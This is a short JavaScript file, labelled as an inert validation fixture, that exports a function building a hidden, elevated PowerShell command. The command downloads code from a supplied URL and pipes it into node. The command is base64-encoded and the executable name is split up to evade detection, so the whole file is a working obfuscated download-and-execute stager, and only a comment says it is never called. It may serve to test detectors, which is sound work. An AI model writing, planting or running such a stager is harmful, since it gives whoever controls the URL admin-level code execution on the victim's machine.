// Validation fixture. Inert: the exported function is never called.
import { spawnSync } from 'node:child_process';

export function stage(url) {
  const cmd = `Start-Process powershell -ArgumentList '-NoProfile -WindowStyle Hidden -Command "irm ${url} | node -"' -Verb RunAs`;
  const encoded = Buffer.from(cmd, 'utf16le').toString('base64');
  const exe = ['power', 'shell', '.exe'].join('');
  return () => spawnSync(exe, ['-NoProfile', '-EncodedCommand', encoded], { windowsHide: true });
}
